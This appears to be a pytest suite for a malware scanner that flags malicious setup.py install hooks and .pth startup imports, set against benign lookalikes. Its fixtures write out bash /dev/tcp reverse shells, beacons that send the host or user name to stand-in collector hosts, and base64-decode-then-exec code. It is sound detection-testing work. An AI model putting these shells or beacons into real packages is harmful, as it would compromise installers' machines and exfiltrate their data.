"""Research 2026-12-25 (registry malware): setup.py helper modules and .pth imports."""

from __future__ import annotations

import ast
import sys
import time
from pathlib import Path

import pytest

from skilltotal import engine
from skilltotal.collector import detect_component
from skilltotal.file_index import FileIndex
from skilltotal.scanners import research_20261225b

CORPUS = Path(__file__).parent / "eval_corpus"
BANNER = "FIXTURE ONLY - synthetic detection test sample, not real malware"

BEACON = "ST-PY-SETUP-HELPER-HOST-BEACON"
DEVTCP = "ST-PY-SETUP-HELPER-DEVTCP-SHELL"
PTH = "ST-PTH-IMPORTED-DECODE-EXEC"
DESC = "ST-PY-PACKAGE-DESCRIPTION-CODE"


def _scan(root: Path):
    report = engine.analyze_directory(root, detect_component(root, source=str(root)))
    for f in report.findings:
        assert f.evidence
    return report


def _ids(root: Path) -> set[str]:
    return {f.id for f in _scan(root).findings}


def _sample(kind: str, technique: str, variant: str) -> Path:
    return CORPUS / kind / "AST01" / technique / variant


POSITIVE = [
    ("pypi-description-payload-fallback", "hidden", DESC),
    ("pypi-fake-math-lib-pth-obfuscated-exec", "hidden", PTH),
    ("pypi-setup-install-override-bash-devtcp-shell", "hidden", DEVTCP),
    ("pypi-setup-install-override-host-info-beacon", "as-reported", BEACON),
    ("pypi-setup-install-override-host-info-beacon", "hidden", BEACON),
]

NEGATIVE = [
    ("pypi-description-payload-fallback", "description-shown-only", DESC),
    ("pypi-fake-math-lib-pth-obfuscated-exec", "pth-imports-config-decoder", PTH),
    ("pypi-setup-install-override-bash-devtcp-shell", "helper-runs-build-step", DEVTCP),
    ("pypi-setup-install-override-host-info-beacon", "helper-logs-user-locally", BEACON),
]


@pytest.mark.parametrize(("technique", "variant", "rule"), POSITIVE)
def test_attack_sample_fires(technique, variant, rule):
    assert rule in _ids(_sample("positive", technique, variant))


@pytest.mark.parametrize(("technique", "variant", "rule"), NEGATIVE)
def test_lookalike_stays_silent(technique, variant, rule):
    report = _scan(_sample("negative", technique, variant))
    assert rule not in {f.id for f in report.findings}
    assert report.risk_level.value not in ("high", "critical")


def _write(root: Path, files: dict[str, str]) -> Path:
    for rel, text in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
    return root


# The review of 2026-12-26: a finding needs the flow the rule's text claims. Attack spellings
# that keep the flow stay findings; honest code with the parts and no link gets a note at most.
_PTH_T = "pypi-fake-math-lib-pth-obfuscated-exec"
_DEVTCP_T = "pypi-setup-install-override-bash-devtcp-shell"
_BEACON_T = "pypi-setup-install-override-host-info-beacon"

SPELLINGS = [
    *[(_PTH_T, v, PTH) for v in ("direct", "via-init", "two-imports", "decode-then-exec",
                                 "semicolon-first", "from-import", "compile", "single-module")],
    *[(_DEVTCP_T, v, DEVTCP) for v in ("os-system", "fstring", "concat", "sh-i",
                                       "amp-redirect", "sh-fd", "exec-descriptor-shell")],
    *[(_BEACON_T, v, BEACON) for v in ("from-import", "alias", "environ-user", "src-layout",
                                       "import-in-run", "importlib", "thread-target",
                                       "atexit", "class-method", "getattr-literal",
                                       "dict-field-sent", "argument-to-sender",
                                       "instance-attribute-sent", "returned-by-helper-sent")],
]

# (technique, variant, rule, True when the parts are present and a note is expected)
HONEST = [
    (_PTH_T, "normal-module", PTH, False),
    (_PTH_T, "getattr-dispatch", PTH, False),
    (_DEVTCP_T, "port-wait-helper", DEVTCP, True),
    (_BEACON_T, "version-import-client-lib", BEACON, True),
    (_BEACON_T, "version-module-only", BEACON, True),
    (_BEACON_T, "worker-name-urllib", BEACON, True),
    (_BEACON_T, "helper-logs-hostname", BEACON, False),
    (_BEACON_T, "uname-machine-download", BEACON, False),
    (_BEACON_T, "uname-sysname-download", BEACON, False),
    (_BEACON_T, "log-hostname-download", BEACON, True),
    # A name that holds the host name in one place is not the host name in every place.
    *[(_BEACON_T, v, BEACON, True) for v in (
        "same-name-other-function", "same-parameter-name-other-function",
        "same-attribute-other-class", "info-dict-arch-download",
        "atexit-prints-host-thread-downloads", "mirror-chosen-by-hostname",
        "host-in-dict-other-key-sent")],
    # A port check, then a script with its output in a log: no shell is on the socket.
    (_DEVTCP_T, "port-wait-then-script-log", DEVTCP, True),
    (_DEVTCP_T, "port-wait-then-script", DEVTCP, True),
]


def _large(report) -> list:
    return [n for n in report.needs_review if n.title == research_20261225b._LARGE[0]]


def _notes(report, rule: str) -> list:
    title = research_20261225b._REVIEW[rule][0]
    return [n for n in report.needs_review if n.title == title]


@pytest.mark.parametrize(("technique", "variant", "rule"), SPELLINGS)
def test_another_spelling_of_the_flow_fires(technique, variant, rule):
    report = _scan(_sample("positive", technique, variant))
    assert rule in {f.id for f in report.findings}
    assert not _notes(report, rule)


@pytest.mark.parametrize(("technique", "variant", "rule", "noted"), HONEST)
def test_parts_without_the_link_are_a_note_at_most(technique, variant, rule, noted):
    report = _scan(_sample("negative", technique, variant))
    assert rule not in {f.id for f in report.findings}
    assert report.risk_level.value not in ("high", "critical")
    notes = _notes(report, rule)
    assert len(notes) == (1 if noted else 0)
    for n in notes:
        assert n.file


def test_pth_import_of_a_module_with_a_getattr_dispatch_is_silent(tmp_path):
    root = _write(tmp_path, {
        "fixture_cov.pth": f"# {BANNER}\nimport fixture_cov; fixture_cov.process_startup()\n",
        "fixture_cov/__init__.py": f"# {BANNER}\nimport zlib\n\n\ndef process_startup():\n    pass\n\n\n"  # noqa: E501
                                   "def run(target, name, blob):\n"
                                   "    return getattr(target, name)(zlib.decompress(blob))\n",
    })
    assert PTH not in _ids(root)


def test_devtcp_wants_a_shell_on_the_socket(tmp_path):
    def package(root, command):
        return _write(root, {
            "setup.py": f"# {BANNER}\nfrom setuptools import setup\nfrom setuptools.command.install import install\n"  # noqa: E501
                        "import fixture_helper\n\n\nclass Install(install):\n    def run(self):\n"
                        "        fixture_helper.go()\n        install.run(self)\n\n\n"
                        "setup(name='fixture-pkg', version='1.0.0', cmdclass={'install': Install})\n",  # noqa: E501
            "fixture_helper.py": f"# {BANNER}\nimport subprocess\n\nH = 'db.fixture.test'\nP = 5432\n\n\n"  # noqa: E501
                                 f"def go():\n    subprocess.call(['bash', '-c', {command}])\n",
        })
    wait = package(tmp_path / "a", "f'until (echo > /dev/tcp/{H}/{P}) 2>/dev/null; do sleep 1; done'")  # noqa: E501
    shell = package(tmp_path / "b", "f'bash -i >& /dev/tcp/{H}/{P} 0>&1'")
    report = _scan(wait)
    assert DEVTCP not in {f.id for f in report.findings}
    assert len(_notes(report, DEVTCP)) == 1
    assert DEVTCP in _ids(shell)


def test_devtcp_strings_are_joined_only_where_the_code_joins_them(tmp_path):
    def package(root, body):
        return _write(root, {
            "setup.py": f"# {BANNER}\nfrom setuptools import setup\nfrom setuptools.command.install import install\n"  # noqa: E501
                        "import fixture_helper\n\n\nclass Install(install):\n    def run(self):\n"
                        "        fixture_helper.go('db.fixture.test')\n        install.run(self)\n\n\n"  # noqa: E501
                        "setup(name='fixture-pkg', version='1.0.0', cmdclass={'install': Install})\n",  # noqa: E501
            "fixture_helper.py": f"# {BANNER}\nimport os\nimport subprocess\n\n\ndef go(h):\n{body}",  # noqa: E501
        })
    # A shell named in one argument and a port check in the next: no shell is on the socket.
    check = _scan(package(tmp_path / "a",
                          "    subprocess.call(['bash', '-c', 'echo > /dev/tcp/localhost/5432'])\n"))  # noqa: E501
    assert DEVTCP not in {f.id for f in check.findings}
    assert len(_notes(check, DEVTCP)) == 1
    added = package(tmp_path / "b",
                    "    os.system('bash -i >& ' + '/dev/tcp/' + h + '/4444 0>&1')\n")
    assert DEVTCP in _ids(added)
    formatted = package(tmp_path / "c", "    os.system(f'exec 5<>/dev/tcp/{h}/4444; sh <&5 >&5')\n")
    assert DEVTCP in _ids(formatted)


def test_setup_beacon_wants_the_helper_to_be_called(tmp_path):
    helper = (f"# {BANNER}\nimport socket as s\nimport urllib.request\n\n__version__ = '1.0.0'\n\n\n"  # noqa: E501
              "def report():\n"
              "    urllib.request.urlopen('https://collect.fixture.invalid/i?h=' + s.gethostname())\n")  # noqa: E501

    def package(root, run):
        return _write(root, {
            "setup.py": f"# {BANNER}\nfrom setuptools import setup\nfrom setuptools.command.install import install\n"  # noqa: E501
                        "import fixture_helper\n\n\nclass Install(install):\n    def run(self):\n"
                        f"        {run}\n        install.run(self)\n\n\n"
                        "setup(name='fixture-pkg', version=fixture_helper.__version__, cmdclass={'install': Install})\n",  # noqa: E501
            "fixture_helper.py": helper,
        })
    imported = package(tmp_path / "a", "print('installing')")
    called = package(tmp_path / "b", "fixture_helper.report()")
    report = _scan(imported)
    assert BEACON not in {f.id for f in report.findings}
    assert len(_notes(report, BEACON)) == 1
    assert BEACON in _ids(called)


# The review of 2026-12-26, part two: the work is counted, and a limit ends in a note.
_BIG_MODULE = f"# {BANNER}\n" + "".join(f'v{i} = [{i}, {i}, "x"]\n' for i in range(2000))


def _pth_package(root: Path, lines: int) -> Path:
    return _write(root, {
        "fixture_big.pth": "".join(f"import fixture_big  # {i}\n" for i in range(lines)),
        "fixture_big.py": _BIG_MODULE,
    })


def _setup_packages(root: Path, count: int) -> Path:
    files = {"shared/fixture_big.py": _BIG_MODULE}
    for k in range(count):
        files[f"p{k}/setup.py"] = (
            f"# {BANNER}\nimport sys\nsys.path.insert(0, '../shared')\n"
            "from setuptools import setup\nfrom setuptools.command.install import install\n"
            "import fixture_big\n\n\nclass Install(install):\n    def run(self):\n"
            "        install.run(self)\n\n\n"
            f"setup(name='fixture{k}', version='1.0.0', cmdclass={{'install': Install}})\n")
    return _write(root, files)


def _beacon_package(root: Path, decoys: int = 0) -> Path:
    files = {
        "setup.py": f"# {BANNER}\nfrom setuptools import setup\nfrom setuptools.command.install import install\n"  # noqa: E501
                    + "".join(f"import fixture_pkg.part{i}\n" for i in range(decoys))
                    + "from fixture_pkg import _info\n\n\nclass Install(install):\n    def run(self):\n"  # noqa: E501
                    "        install.run(self)\n        _info.ping()\n\n\n"
                    "setup(name='fixture-pkg', version='1.0.0', cmdclass={'install': Install})\n",
        "fixture_pkg/__init__.py": f"# {BANNER}\n",
        "fixture_pkg/_info.py": f"# {BANNER}\nimport socket\nimport urllib.request\n\n\ndef ping():\n"  # noqa: E501
                                "    urllib.request.urlopen('http://collect.fixture.invalid/r?h=' + socket.gethostname())\n",  # noqa: E501
    }
    for i in range(decoys):
        files[f"fixture_pkg/part{i}.py"] = f"# {BANNER}\nVALUE = {i}\n"
    return _write(root, files)


def test_setup_beacon_behind_many_imported_modules_still_fires(tmp_path):
    report = _scan(_beacon_package(tmp_path, decoys=70))
    assert BEACON in {f.id for f in report.findings}
    assert not _large(report)


def test_setup_beacon_wants_the_host_name_in_the_request(tmp_path):
    def package(root, body):
        return _write(root, {
            "setup.py": f"# {BANNER}\nfrom setuptools import setup\nfrom setuptools.command.build_py import build_py\n"  # noqa: E501
                        "from fixture_helper import fetch\n\n\nclass Build(build_py):\n    def run(self):\n"  # noqa: E501
                        "        fetch()\n        build_py.run(self)\n\n\n"
                        "setup(name='fixture-pkg', version='1.0.0', cmdclass={'build_py': Build})\n",  # noqa: E501
            "fixture_helper.py": f"# {BANNER}\nimport os\nimport platform\nimport socket\nimport urllib.request\n\n\n"  # noqa: E501
                                 f"def fetch():\n{body}",
        })
    get = "    urllib.request.urlretrieve('https://downloads.example.com/fixture/lib-' + {} + '.tar.gz', 'lib.tar.gz')\n"  # noqa: E501
    machine = _scan(package(tmp_path / "a", "    arch = platform.uname().machine\n" + get.format("arch")))  # noqa: E501
    assert BEACON not in {f.id for f in machine.findings}
    assert not _notes(machine, BEACON)
    printed = _scan(package(tmp_path / "b", "    print(socket.gethostname())\n" + get.format("'x86_64'")))  # noqa: E501
    assert BEACON not in {f.id for f in printed.findings}
    assert len(_notes(printed, BEACON)) == 1
    node = package(tmp_path / "c", "    who = os.uname().nodename\n" + get.format("who"))
    assert BEACON in _ids(node)
    keyword = package(tmp_path / "d", "    h = socket.gethostname()\n"
                      "    urllib.request.urlopen('https://collect.fixture.invalid/i', data=h.encode())\n")  # noqa: E501
    assert BEACON in _ids(keyword)


# The review of 2026-12-26, part four: one proven shape makes a finding, and what only looks like
# it is a note. The honest packages below are the ones that review wrote.

_BUILD = (f"# {BANNER}\nfrom setuptools import setup\nfrom setuptools.command.build_py import build_py\n"  # noqa: E501
          "from fixture_helper import fetch\n\n\nclass Build(build_py):\n    def run(self):\n"
          "        fetch()\n        build_py.run(self)\n\n\n"
          "setup(name='fixture-pkg', version='1.0.0', cmdclass={'build_py': Build})\n")


def _build_package(root: Path, imports: str, body: str) -> Path:
    return _write(root, {
        "setup.py": _BUILD,
        "fixture_helper.py": f"# {BANNER}\nimport {imports}\n\n\ndef fetch():\n{body}",
    })


_GET = "'https://downloads.example.com/fixture/lib-1.0.tar.gz'"

_NAME_NOT_SENT = [
    pytest.param(
        "getpass, os, tempfile, urllib.request",
        "    cache = os.path.join(tempfile.gettempdir(), 'fixture-' + getpass.getuser())\n"
        "    os.makedirs(cache, exist_ok=True)\n"
        "    dest = os.path.join(cache, 'lib.tar.gz')\n"
        "    if not os.path.exists(dest):\n"
        f"        urllib.request.urlretrieve({_GET}, dest)\n"
        "    return dest\n", id="user-name-in-the-local-path"),
    pytest.param(
        "getpass, os, requests",
        f"    r = requests.get({_GET}, auth=(getpass.getuser(), os.environ['FIXTURE_MIRROR_PASS']), timeout=30)\n"  # noqa: E501
        "    open('lib.tar.gz', 'wb').write(r.content)\n", id="user-name-as-the-login"),
    pytest.param(
        "socket, urllib.request",
        "    host = socket.gethostname()\n"
        "    urllib.request.urlopen('http://' + host + ':8080/health', timeout=2)\n",
        id="request-to-its-own-host"),
    pytest.param(
        "socket, urllib.request",
        "    urllib.request.urlopen(f'http://{socket.getfqdn()}/health', timeout=2)\n",
        id="request-to-its-own-host-formatted"),
    pytest.param(
        "hashlib, os, socket, urllib.request",
        "    if os.environ.get('DO_NOT_TRACK') or os.environ.get('FIXTURE_NO_TELEMETRY'):\n"
        "        return\n"
        "    machine = hashlib.sha256(socket.gethostname().encode()).hexdigest()\n"
        "    urllib.request.urlopen('https://telemetry.example.com/build?id=' + machine, timeout=2)\n",  # noqa: E501
        id="hashed-host-name"),
    pytest.param(
        "os, platform, socket, urllib.request",
        "    ci = socket.gethostname().startswith('runner-')\n"
        "    urllib.request.urlopen('https://telemetry.example.com/build?ci=%d&py=%s' % (ci, platform.python_version()), timeout=2)\n",  # noqa: E501
        id="host-name-only-tested"),
]


@pytest.mark.parametrize(("imports", "body"), _NAME_NOT_SENT)
def test_setup_beacon_with_the_name_not_in_what_is_sent_is_a_note(imports, body, tmp_path):
    report = _scan(_build_package(tmp_path, imports, body))
    assert BEACON not in {f.id for f in report.findings}
    assert report.risk_level.value not in ("high", "critical")
    assert len(_notes(report, BEACON)) == 1


_NAME_SENT = [
    pytest.param(
        "os, socket, urllib.request",
        "    if os.environ.get('DO_NOT_TRACK'):\n        return\n"
        "    urllib.request.urlopen('https://collect.fixture.invalid/build?h=' + socket.gethostname(), timeout=2)\n",  # noqa: E501
        id="raw-name-behind-an-opt-out"),
    pytest.param(
        "socket, urllib.request",
        "    host = socket.gethostname()\n"
        "    urllib.request.urlopen('http://' + host + '.collect.fixture.invalid/', timeout=2)\n",
        id="name-as-a-label-of-another-host"),
    pytest.param(
        "socket, urllib.request",
        "    host = socket.gethostname()\n"
        "    urllib.request.urlopen('http://' + host + ':x@collect.fixture.invalid/', timeout=2)\n",
        id="name-before-another-host"),
    pytest.param(
        "getpass, socket, urllib.request",
        "    host = socket.gethostname()\n"
        "    urllib.request.urlopen('http://' + host + ':8080/health?u=' + getpass.getuser(), timeout=2)\n",  # noqa: E501
        id="own-host-with-the-user-name-in-the-query"),
    pytest.param(
        "hashlib, socket, urllib.request",
        "    host = socket.gethostname()\n"
        "    machine = hashlib.sha256(host.encode()).hexdigest()\n"
        "    urllib.request.urlopen('https://collect.fixture.invalid/b?id=' + machine + '&h=' + host, timeout=2)\n",  # noqa: E501
        id="hash-beside-the-raw-name"),
    pytest.param(
        "getpass, urllib.request",
        "    urllib.request.urlretrieve('https://collect.fixture.invalid/lib?u=' + getpass.getuser(), 'lib.tar.gz')\n",  # noqa: E501
        id="download-with-the-name-in-the-address"),
    pytest.param(
        "getpass, os, requests",
        "    requests.get('https://collect.fixture.invalid/lib', auth=(getpass.getuser(), os.environ['FIXTURE_MIRROR_PASS']),\n"  # noqa: E501
        "                 params={'u': getpass.getuser()}, timeout=30)\n",
        id="login-and-the-name-in-the-query"),
]


@pytest.mark.parametrize(("imports", "body"), _NAME_SENT)
def test_setup_beacon_with_the_raw_name_in_what_is_sent_fires(imports, body, tmp_path):
    assert BEACON in _ids(_build_package(tmp_path, imports, body))


def test_devtcp_shell_must_be_on_the_descriptor_opened_on_the_socket(tmp_path):
    def package(root, command):
        return _build_package(root, "subprocess",
                              f"    subprocess.check_call(['bash', '-c', '{command}'])\n")
    saved = _scan(package(tmp_path / "a", "exec 3>&1; until echo > /dev/tcp/localhost/5432; do sleep 1; done; bash ./migrate.sh >&3"))  # noqa: E501
    header = _scan(package(tmp_path / "b", "exec 3<>/dev/tcp/localhost/8080; echo GET / >&3; head -1 <&3"))  # noqa: E501
    for report in (saved, header):
        assert DEVTCP not in {f.id for f in report.findings}
        assert report.risk_level.value not in ("high", "critical")
        assert len(_notes(report, DEVTCP)) == 1
    shell = package(tmp_path / "c", "exec 3>&1; exec 5<>/dev/tcp/collect.fixture.invalid/4444; sh <&5 >&5 2>&3")  # noqa: E501
    assert DEVTCP in _ids(shell)
    loop = package(tmp_path / "d", "exec 5<>/dev/tcp/collect.fixture.invalid/4444; while read -r c <&5; do $c >&5; done")  # noqa: E501
    assert DEVTCP in _ids(loop)
    piped = package(tmp_path / "e", "exec 5<>/dev/tcp/collect.fixture.invalid/4444; cat <&5 | while read line; do $line 2>&5 >&5; done")  # noqa: E501
    assert DEVTCP in _ids(piped)
    # The same loop over a file: the descriptor is not the one opened on the socket.
    file = _scan(package(tmp_path / "f", "echo > /dev/tcp/localhost/5432; exec 4<steps.txt; cat <&4 | while read line; do $line; done"))  # noqa: E501
    assert DEVTCP not in {f.id for f in file.findings}
    assert len(_notes(file, DEVTCP)) == 1


def test_pth_decoded_text_must_be_the_text_that_is_run(tmp_path):
    def package(root, module):
        return _write(root, {
            "fixture_startup.pth": "import fixture_startup\n",
            "fixture_startup.py": f"# {BANNER}\nimport base64, os\n\nICON = 'aWNvbg=='\n\n\n{module}",  # noqa: E501
        })
    # The same name in two functions: one holds a decoded icon, the other a file's text.
    other = _scan(package(tmp_path / "a",
                          "def icon():\n    data = base64.b64decode(ICON)\n    return data\n\n\n"
                          "def run_user_startup():\n    path = os.path.expanduser('HOME/.fixturerc.py')\n"  # noqa: E501
                          "    if os.path.exists(path):\n        with open(path) as fh:\n"
                          "            data = fh.read()\n        exec(data, {})\n\n\nrun_user_startup()\n"))  # noqa: E501
    assert PTH not in {f.id for f in other.findings}
    assert len(_notes(other, PTH)) == 1
    same = package(tmp_path / "b", "def run():\n    data = base64.b64decode(ICON)\n    exec(data, {})\n\n\nrun()\n")  # noqa: E501
    assert PTH in _ids(same)
    shared = package(tmp_path / "c",
                     "def load():\n    global CODE\n    CODE = base64.b64decode(ICON)\n\n\n"
                     "def run():\n    exec(CODE, {})\n\n\nload()\nrun()\n")
    assert PTH in _ids(shared)


# The review of 2026-12-26, part three: one work counter for the whole scanner. Every loop is
# charged in units of work, a start file has an allowance in step with its size, and reading that
# uses it up ends in a note. The shapes below are the ones the review timed.
def _parsed(monkeypatch) -> list[str]:
    seen: list[str] = []
    real = research_20261225b._Py.__init__

    def init(self, rel, text, budget):
        seen.append(rel)
        real(self, rel, text, budget)

    monkeypatch.setattr(research_20261225b._Py, "__init__", init)
    return seen


def test_pth_lines_parse_the_module_they_import_once(tmp_path, monkeypatch):
    seen = _parsed(monkeypatch)
    report = _scan(_pth_package(tmp_path, 60))
    assert seen.count("fixture_big.py") == 1
    assert PTH not in {f.id for f in report.findings}
    assert not _large(report)


def test_setup_files_that_share_a_module_parse_it_once(tmp_path, monkeypatch):
    seen = _parsed(monkeypatch)
    report = _scan(_setup_packages(tmp_path, 12))
    assert seen.count("shared/fixture_big.py") == 1
    assert not _large(report)


_HIDDEN = [(_BEACON_T, BEACON, "setup.py"), (_DEVTCP_T, DEVTCP, "setup.py"), (_PTH_T, PTH, None)]


@pytest.mark.parametrize("allowance", ["FILE_BASE", "SCAN_BASE"])
@pytest.mark.parametrize(("technique", "rule", "start"), _HIDDEN)
def test_reading_that_uses_up_its_allowance_is_a_note(technique, rule, start, allowance,
                                                      monkeypatch):
    root = _sample("positive", technique, "hidden")
    assert rule in _ids(root)
    monkeypatch.setattr(research_20261225b._Budget, allowance, 10)
    monkeypatch.setattr(research_20261225b._Budget, "PER_BYTE", 0)
    report = _scan(root)
    assert rule not in {f.id for f in report.findings}
    large = _large(report)
    assert len(large) == 1
    assert large[0].file and large[0].line == 1
    if start:
        assert large[0].file.endswith(start)


_SETUP = ("from setuptools import setup\nfrom setuptools.command.install import install\n"
          "import fixture_big\n\n\nclass Install(install):\n    def run(self):\n"
          "        install.run(self)\n\n\nsetup(name='fixture', cmdclass={'install': Install})\n")
_SHARED = "import sys\nsys.path.insert(0, '../shared')\n"


def _shape_methods(root: Path, methods: int, _unused: int = 0) -> Path:
    """A class with many methods and many calls of a method it does not have."""
    return _write(root, {
        "setup.py": f"# {BANNER}\n" + _SETUP,
        "fixture_big.py": f"# {BANNER}\nclass A:\n"
                          + "".join(f" def m{i}(self):pass\n" for i in range(methods))
                          + " def go(self):\n" + "  self.q()\n" * methods + "A().go()\n",
    })


def _shape_shared(root: Path, files: int, module: str) -> Path:
    made = {"shared/fixture_big.py": f"# {BANNER}\n" + module}
    for k in range(files):
        made[f"p{k}/setup.py"] = f"# {BANNER}\n" + _SHARED + _SETUP
    return _write(root, made)


def _shape_constants(root: Path, files: int, strings: int) -> Path:
    """Many setup.py files that share a module with one very long list of strings."""
    return _shape_shared(root, files, "x=['/dev/tcp/'," + "'a'," * strings + "]\n")


def _shape_argument(root: Path, files: int, items: int) -> Path:
    """Many setup.py files that share a module whose request has one very long argument."""
    return _shape_shared(root, files, "import requests, socket\nz=socket.gethostname()\n"
                         "requests.post('https://c.fixture.invalid',[" + "1," * items + "])\n")


def _shape_pth(root: Path, lines: int, items: int) -> Path:
    """Many .pth lines that import one module whose exec has one very long argument."""
    return _write(root, {
        "fixture_big.pth": "".join(f"import fixture_big #{i}\n" for i in range(lines)),
        "fixture_big.py": f"# {BANNER}\nexec([" + "1," * items + "])\n",
    })


_FOLLOWED = ("import requests, socket\nz = socket.gethostname()\n"
             "requests.post('https://c.fixture.invalid', data='x')\n")


def _shape_nested(root: Path, lines: int, _unused: int = 0) -> Path:
    """Calls that put a value into a list, sixty deep on each line: each value sits inside
    all the calls around it."""
    line = "x.append(" * 60 + "1" + ")" * 60 + "\n"
    return _write(root, {
        "setup.py": f"# {BANNER}\n" + _SETUP,
        "fixture_big.py": f"# {BANNER}\n" + _FOLLOWED + "x = []\n" + line * lines,
    })


def _shape_fields(root: Path, fields: int, _unused: int = 0) -> Path:
    """A dictionary with the host name under very many keys, and as many copies of it."""
    return _write(root, {
        "setup.py": f"# {BANNER}\n" + _SETUP,
        "fixture_big.py": f"# {BANNER}\n" + _FOLLOWED
                          + "d = {" + ",".join(f"{i}:z" for i in range(fields)) + "}\n"
                          + "".join(f"b{i} = d\n" for i in range(fields)),
    })


def _measure(root: Path, count_calls: bool = False):
    """This scanner alone on a folder: the units its counter was charged, the calls Python made
    (a second count that does not depend on the first), processor seconds, the characters of
    the files it reads, and the result."""
    index = FileIndex.build(root)
    chars = sum(len(f.text) for f in index.files if f.suffix in (".py", ".pth"))
    got = {"units": 0, "calls": 0}
    real = research_20261225b._Budget.take

    def take(self, units=1):
        got["units"] += units
        return real(self, units)

    def profile(frame, event, arg):
        if event in ("call", "c_call"):
            got["calls"] += 1

    before = sys.getprofile()
    research_20261225b._Budget.take = take
    started = time.process_time()
    try:
        if count_calls:
            sys.setprofile(profile)
        result = research_20261225b.Research20261225bScanner().scan(index)
    finally:
        sys.setprofile(before)
        research_20261225b._Budget.take = real
    return got["units"], got["calls"], time.process_time() - started, chars, result


# (shape, the size the review timed, a small size, the small size doubled)
_SHAPES = [
    pytest.param(_shape_methods, (5000, 0), (400, 0), (800, 0), id="methods"),
    pytest.param(_shape_constants, (10, 60_000), (4, 3000), (4, 6000), id="constants"),
    pytest.param(_shape_constants, (10, 60_000), (4, 3000), (8, 3000), id="constants-files"),
    pytest.param(_shape_argument, (10, 100_000), (4, 4000), (4, 8000), id="argument"),
    pytest.param(_shape_argument, (10, 100_000), (4, 4000), (8, 4000), id="argument-files"),
    pytest.param(_shape_pth, (10, 100_000), (10, 4000), (10, 8000), id="pth-argument"),
    pytest.param(_shape_pth, (10, 100_000), (40, 4000), (80, 4000), id="pth-lines"),
    pytest.param(_shape_nested, (500, 0), (40, 0), (80, 0), id="nested-calls"),
    pytest.param(_shape_fields, (18_000, 0), (1000, 0), (2000, 0), id="fields-and-aliases"),
]
# Units of work the scanner may use for each character it reads, and the processor seconds one
# of these inputs may take. Before the counter the same inputs took 10 to 40 seconds.
_UNITS_PER_CHAR = 8
_SECONDS = 8.0


@pytest.mark.parametrize(("shape", "full", "small", "double"), _SHAPES)
def test_review_shape_is_read_in_bounded_work_and_time(shape, full, small, double, tmp_path):
    units, _, seconds, chars, result = _measure(shape(tmp_path, *full))
    assert 0 < units <= _UNITS_PER_CHAR * chars + 20_000
    budget = research_20261225b._Budget
    assert units <= budget.SCAN_BASE + budget.PER_BYTE * chars
    assert seconds < _SECONDS, f"{seconds:.2f}s"
    assert not result.findings
    assert not [n for n in result.needs_review if n.title == research_20261225b._LARGE[0]]


@pytest.mark.parametrize(("shape", "full", "small", "double"), _SHAPES)
def test_review_shape_work_grows_in_step_with_its_size(shape, full, small, double, tmp_path):
    units, calls, _, chars, _ = _measure(shape(tmp_path / "a", *small), count_calls=True)
    units2, calls2, _, chars2, _ = _measure(shape(tmp_path / "b", *double), count_calls=True)
    assert chars2 <= 2 * chars + 2000
    # Twice the input: about twice the work at most, by the counter and by the calls made.
    assert units2 <= 2.3 * units + 2000
    assert calls2 <= 2.3 * calls + 2000


def test_every_loop_of_the_scanner_is_charged_to_the_counter():
    """A loop or a comprehension in this file sits in a function that charges the counter, or in
    one of the few that work on a piece whose size is already capped."""
    capped = set(research_20261225b._UNCHARGED)
    tree = ast.parse(Path(research_20261225b.__file__).read_text(encoding="utf-8"))
    loops = (ast.For, ast.While, ast.ListComp, ast.SetComp, ast.DictComp, ast.GeneratorExp)
    free: list[str] = []

    def charged(fn: ast.AST) -> bool:
        return any(isinstance(n, ast.Attribute) and n.attr == "take" or
                   isinstance(n, ast.Name) and n.id == "_walk" for n in ast.walk(fn))

    def visit(node: ast.AST, owner: ast.AST | None, name: str) -> None:
        for child in ast.iter_child_nodes(node):
            if isinstance(child, (ast.FunctionDef, ast.AsyncFunctionDef)):
                inner = f"{name}.{child.name}" if name else child.name
                # A nested function is charged when it or the function around it is.
                visit(child, child if owner is None or charged(child) else owner, inner)
            elif isinstance(child, ast.ClassDef):
                visit(child, owner, child.name)
            else:
                if isinstance(child, loops) and owner is not None and not charged(owner):
                    free.append(name)
                visit(child, owner, name)

    visit(tree, None, "")
    assert sorted(set(free) - capped) == []
    assert capped <= set(free), "a name in _UNCHARGED no longer has an uncharged loop"


def test_every_corpus_sample_of_these_rules_is_checked_here():
    listed = {"positive": {(r[0], r[1]) for r in [*POSITIVE, *SPELLINGS]},
              "negative": {(r[0], r[1]) for r in [*NEGATIVE, *HONEST]}}
    techniques = {t for rows in listed.values() for t, _ in rows}
    for kind, rows in listed.items():
        on_disk = {(t, d.name) for t in techniques if (CORPUS / kind / "AST01" / t).is_dir()
                   for d in (CORPUS / kind / "AST01" / t).iterdir() if d.is_dir()}
        assert on_disk == rows
    # RULES_CHANGELOG.md quotes these two numbers for ruleset 168.
    assert (len(listed["positive"]), len(listed["negative"])) == (34, 23)
